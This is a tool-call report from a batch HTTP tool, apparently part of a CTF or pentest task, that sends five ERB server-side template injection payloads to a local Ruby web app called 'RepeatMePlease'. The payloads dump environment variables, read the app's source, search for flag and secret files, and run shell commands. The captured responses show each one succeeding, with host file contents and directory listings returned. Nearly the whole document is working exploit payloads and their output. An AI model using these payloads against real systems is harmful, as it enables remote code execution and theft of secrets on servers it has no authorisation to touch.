# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: rce_env_rb_result_template
- **Call ID**: 3JP3VUhpgDl1F4gBXXxGVmwVIs5

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 8192
method: POST
packet: |-
    POST /generate HTTP/1.1
    Host: 127.0.0.1:4567
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    sentence={{PATH}}&number=1
paths: |-
    %3C%25%3D+ENV.to_a.map%7B%7Ck%2Cv%7C+%22%24%7Bk%7D=%24%7Bv%7D%22%7D.join%28%27%3B%3B%3B%27%29+%25%3E
    %3C%25%3D+File.read%28%27%2Fapp%2Fapp.rb%27%29.lines%5B88..%5D.join+%25%3E
    %3C%25%3D+%60find+%2Fusr+%2Fetc+-maxdepth+4+-name+%27flag%2A%27+-o+-name+%27%2Aflag%2A%27+-o+-name+%27%2Actf%2A%27+-o+-name+%27%2Asecret%2A%27+2%3E%2Fdev%2Fnull%60+%25%3E
    %3C%25%3D+%60cat+%2Fetc%2Fhosts%3B+echo+%27---%27%3B+cat+%2Fetc%2Fhostname+2%3E%2Fdev%2Fnull%60+%25%3E
    %3C%25%3D+%60ls+-la+%2Fusr%2Flocal%2Fshare+%2Fusr%2Fshare+%2Fetc%2Fprofile.d+%2Fetc%2Fenvironment+2%3E%2Fdev%2Fnull%60+%25%3E
redirect-times: 0
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 3, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [2/5] %3C%25%3D+File.read%28%27%2Fapp%2Fapp.rb%27%29.lines%5B88..%5D.join+%25%3E -> Status: 200, Size: 3821 bytes
[info] [1/5] %3C%25%3D+ENV.to_a.map%7B%7Ck%2Cv%7C+%22%24%7Bk%7D=%24%7Bv%7D%22%7D.join%28%27%3B%3B%3B%27%29+%25%3E -> Status: 200, Size: 1882 bytes
[info] [4/5] %3C%25%3D+%60cat+%2Fetc%2Fhosts%3B+echo+%27---%27%3B+cat+%2Fetc%2Fhostname+2%3E%2Fdev%2Fnull%60+%25%3E -> Status: 200, Size: 1930 bytes
[info] [5/5] %3C%25%3D+%60ls+-la+%2Fusr%2Flocal%2Fshare+%2Fusr%2Fshare+%2Fetc%2Fprofile.d+%2Fetc%2Fenvironment+2%3E%2Fdev%2Fnull%60+%25%3E -> Status: 200, Size: 5919 bytes
[info] [3/5] %3C%25%3D+%60find+%2Fusr+%2Fetc+-maxdepth+4+-name+%27flag%2A%27+-o+-name+%27%2Aflag%2A%27+-o+-name+%27%2Actf%2A%27+-o+-name+%27%2Asecret%2A%27+2%3E%2Fdev%2Fnull%60+%25%3E -> Status: 200, Size: 2819 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3720867595.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #2 ---
Path: %3C%25%3D+File.read%28%27%2Fapp%2Fapp.rb%27%29.lines%5B88..%5D.join+%25%3E
Status: 200
Size: 3821 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 3821

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>          var regex = /^[a-zA-Z0-9\s]+$/;
          if(!regex.test($("#sentence").val())) {
            alert("Sentence should not contain special characters");
            return false;
          }
          
        });

      });
    </script>
  </body>
</html>




@@result
<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for <%= @number %> times
            </div>
            <div class="card-body">
              <% @output.each do |line| %>
                <p><%= line %></p>
                <hr>
              <% end %>
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


--- Request #1 ---
Path: %3C%25%3D+ENV.to_a.map%7B%7Ck%2Cv%7C+%22%24%7Bk%7D=%24%7Bv%7D%22%7D.join%28%27%3B%3B%3B%27%29+%25%3E
Status: 200
Size: 1882 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1882

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v};;;${k}=${v}</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


--- Request #4 ---
Path: %3C%25%3D+%60cat+%2Fetc%2Fhosts%3B+echo+%27---%27%3B+cat+%2Fetc%2Fhostname+2%3E%2Fdev%2Fnull%60+%25%3E
Status: 200
Size: 1930 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1930

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>127.0.0.1	localhost
::1	localhost ip6-localhost ip6-loopback
fe00::	ip6-localnet
ff00::	ip6-mcastprefix
ff02::1	ip6-allnodes
ff02::2	ip6-allrouters
172.18.0.2	662399a79505
---
662399a79505
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


--- Request #5 ---
Path: %3C%25%3D+%60ls+-la+%2Fusr%2Flocal%2Fshare+%2Fusr%2Fshare+%2Fetc%2Fprofile.d+%2Fetc%2Fenvironment+2%3E%2Fdev%2Fnull%60+%25%3E
Status: 200
Size: 5919 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 5919

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>-rw-r--r-- 1 root root    0 Nov 14  2022 /etc/environment

/etc/profile.d:
total 8
drwxr-xr-x 2 root root 4096 Sep  3  2022 .
drwxr-xr-x 1 root root 4096 Sep 16 08:31 ..

/usr/local/share:
total 20
drwxr-xr-x 1 root root  4096 Nov 15  2022 .
drwxr-xr-x 1 root root  4096 Nov 16  2022 ..
drwxr-xr-x 2 root root  4096 Nov 15  2022 ca-certificates
drwxrwsr-x 2 root staff 4096 Nov 15  2022 fonts
drwxr-xr-x 1 root root  4096 Nov 16  2022 man

/usr/share:
total 296
drwxr-xr-x  1 root root 4096 Nov 16  2022 .
drwxr-xr-x  1 root root 4096 Nov 14  2022 ..
drwxr-xr-x  2 root root 4096 Nov 15  2022 ImageMagick-6
drwxr-xr-x  3 root root 4096 Nov 15  2022 X11
drwxr-xr-x  1 root root 4096 Nov 16  2022 aclocal
drwxr-xr-x  3 root root 4096 Nov 15  2022 aclocal-1.16
drwxr-xr-x  2 root root 4096 Nov 14  2022 adduser
drwxr-xr-x  1 root root 4096 Nov 15  2022 applications
drwxr-xr-x  3 root root 4096 Nov 15  2022 apport
drwxr-xr-x  7 root root 4096 Nov 15  2022 autoconf
drwxr-xr-x  4 root root 4096 Nov 15  2022 automake-1.16
drwxr-xr-x  2 root root 4096 Nov 14  2022 base-files
drwxr-xr-x  2 root root 4096 Nov 14  2022 base-passwd
drwxr-xr-x  1 root root 4096 Jun 10  2021 bash-completion
drwxr-xr-x  2 root root 4096 Nov 15  2022 binfmts
drwxr-xr-x  1 root root 4096 Nov 15  2022 bug
drwxr-xr-x  3 root root 4096 Nov 15  2022 ca-certificates
drwxr-xr-x  2 root root 4096 Nov 14  2022 common-licenses
drwxr-xr-x  2 root root 4096 Nov 14  2022 debconf
drwxr-xr-x  2 root root 4096 Nov 14  2022 debianutils
drwxr-xr-x  2 root root 4096 Sep  3  2022 dict
drwxr-xr-x  4 root root 4096 Nov 15  2022 djvu
drwxr-xr-x  1 root root 4096 Nov 16  2022 doc
drwxr-xr-x  1 root root 4096 Nov 15  2022 doc-base
drwxr-xr-x  1 root root 4096 Nov 15  2022 dpkg
drwxr-xr-x  1 root root 4096 Nov 15  2022 emacs
drwxr-xr-x  2 root root 4096 Nov 15  2022 et
drwxr-xr-x  3 root root 4096 Nov 15  2022 file
drwxr-xr-x  3 root root 4096 Nov 15  2022 fontconfig
drwxr-xr-x  3 root root 4096 Nov 15  2022 fonts
drwxr-xr-x  3 root root 4096 Jan 10  2021 gcc
drwxr-xr-x  1 root root 4096 Jan 10  2021 gdb
drwxr-xr-x  3 root root 4096 Nov 15  2022 gettext
drwxr-xr-x  2 root root 4096 Nov 15  2022 gir-1.0
drwxr-xr-x  4 root root 4096 Nov 15  2022 git-core
drwxr-xr-x  3 root root 4096 Nov 15  2022 gitweb
drwxr-xr-x  7 root root 4096 Nov 15  2022 glib-2.0
drwxr-xr-x  2 root root 4096 Nov 15  2022 gnupg
drwxr-xr-x  3 root root 4096 Nov 15  2022 icons
drwxr-xr-x  3 root root 4096 Nov 15  2022 icu
drwxr-xr-x  1 root root 4096 Nov 15  2022 info
drwxr-xr-x  2 root root 4096 Nov 14  2022 keyrings
drwxr-xr-x  2 root root 4096 Nov 14  2022 libc-bin
drwxr-xr-x  2 root root 4096 Nov 15  2022 libthai
drwxr-xr-x  5 root root 4096 Nov 15  2022 libtool
drwxr-xr-x  1 root root 4096 Nov 14  2022 lintian
drwxr-xr-x  1 root root 4096 Nov 15  2022 locale
drwxr-xr-x  1 root root 4096 Nov 15  2022 man
drwxr-xr-x  1 root root 4096 Nov 15  2022 menu
drwxr-xr-x  3 root root 4096 Nov 15  2022 mercurial
drwxr-xr-x 15 root root 4096 Nov 15  2022 mime
drwxr-xr-x  1 root root 4096 Nov 15  2022 misc
drwxr-xr-x  2 root root 4096 Nov 15  2022 mysql-common
drwxr-xr-x  2 root root 4096 Nov 14  2022 pam
drwxr-xr-x  2 root root 4096 Nov 14  2022 pam-configs
drwxr-xr-x  3 root root 4096 Nov 15  2022 perl
drwxr-xr-x  1 root root 4096 Nov 15  2022 perl5
drwxr-xr-x  1 root root 4096 Nov 15  2022 pixmaps
-rwxr-xr-x  1 root root 2047 Apr 21  2020 pkg-config-crosswrapper
-rwxr-xr-x  1 root root 1826 Apr 21  2020 pkg-config-dpkghook
drwxr-xr-x  2 root root 4096 Nov 15  2022 pkgconfig
drwxr-xr-x  3 root root 4096 Sep  1  2022 polkit-1
drwxr-xr-x  1 root root 4096 Nov 15  2022 python3
drwxr-xr-x  2 root root 4096 Nov 15  2022 readline
drwxr-xr-x  3 root root 4096 Nov 15  2022 sensible-utils
drwxr-xr-x  3 root root 4096 Nov 15  2022 sgml
drwxr-xr-x  2 root root 4096 Nov 14  2022 tabset
drwxr-xr-x  2 root root 4096 Jan  1  2021 terminfo
drwxr-xr-x  2 root root 4096 Nov 15  2022 thumbnailers
drwxr-xr-x  2 root root 4096 Nov 15  2022 ucf
drwxr-xr-x  3 root root 4096 Nov 15  2022 vala
drwxr-xr-x  3 root root 4096 Nov 15  2022 xml
drwxr-xr-x 20 root root 4096 Nov 14  2022 zoneinfo
drwxr-xr-x  1 root root 4096 Nov 15  2022 zsh
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


--- Request #3 ---
Path: %3C%25%3D+%60find+%2Fusr+%2Fetc+-maxdepth+4+-name+%27flag%2A%27+-o+-name+%27%2Aflag%2A%27+-o+-name+%27%2Actf%2A%27+-o+-name+%27%2Asecret%2A%27+2%3E%2Fdev%2Fnull%60+%25%3E
Status: 200
Size: 2819 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 2819

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>/usr/bin/dpkg-buildflags
/usr/share/doc/libctf-nobfd0
/usr/share/doc/libctf0
/usr/share/man/man3/security_compute_av_flags_raw.3.gz
/usr/share/man/man3/set_matchpathcon_flags.3.gz
/usr/share/man/man3/security_compute_av_flags.3.gz
/usr/share/man/man1/dpkg-buildflags.1.gz
/usr/share/dpkg/buildflags.mk
/usr/include/x86_64-linux-gnu/asm/processor-flags.h
/usr/include/x86_64-linux-gnu/bits/termios-c_cflag.h
/usr/include/x86_64-linux-gnu/bits/termios-c_oflag.h
/usr/include/x86_64-linux-gnu/bits/termios-c_iflag.h
/usr/include/x86_64-linux-gnu/bits/ss_flags.h
/usr/include/x86_64-linux-gnu/bits/waitflags.h
/usr/include/x86_64-linux-gnu/bits/termios-c_lflag.h
/usr/include/x86_64-linux-gnu/bits/mman-map-flags-generic.h
/usr/include/lzma/stream_flags.h
/usr/include/linux/tty_flags.h
/usr/include/linux/kernel-page-flags.h
/usr/lib/x86_64-linux-gnu/libctf-nobfd.so.0.0.0
/usr/lib/x86_64-linux-gnu/libctf-nobfd.so.0
/usr/lib/x86_64-linux-gnu/libctf.so.0
/usr/lib/x86_64-linux-gnu/libctf.so.0.0.0
/usr/lib/python3.9/secrets.py
/usr/lib/python3.9/__pycache__/secrets.cpython-39.pyc
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      %3C%25%3D+File.read%28%27%2Fapp%2Fapp.rb%27%2...   200      3821      
[info] 1      %3C%25%3D+ENV.to_a.map%7B%7Ck%2Cv%7C+%22%24%7...   200      1882      
[info] 4      %3C%25%3D+%60cat+%2Fetc%2Fhosts%3B+echo+%27--...   200      1930      
[info] 5      %3C%25%3D+%60ls+-la+%2Fusr%2Flocal%2Fshare+%2...   200      5919      
[info] 3      %3C%25%3D+%60find+%2Fusr+%2Fetc+-maxdepth+4+-...   200      2819      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
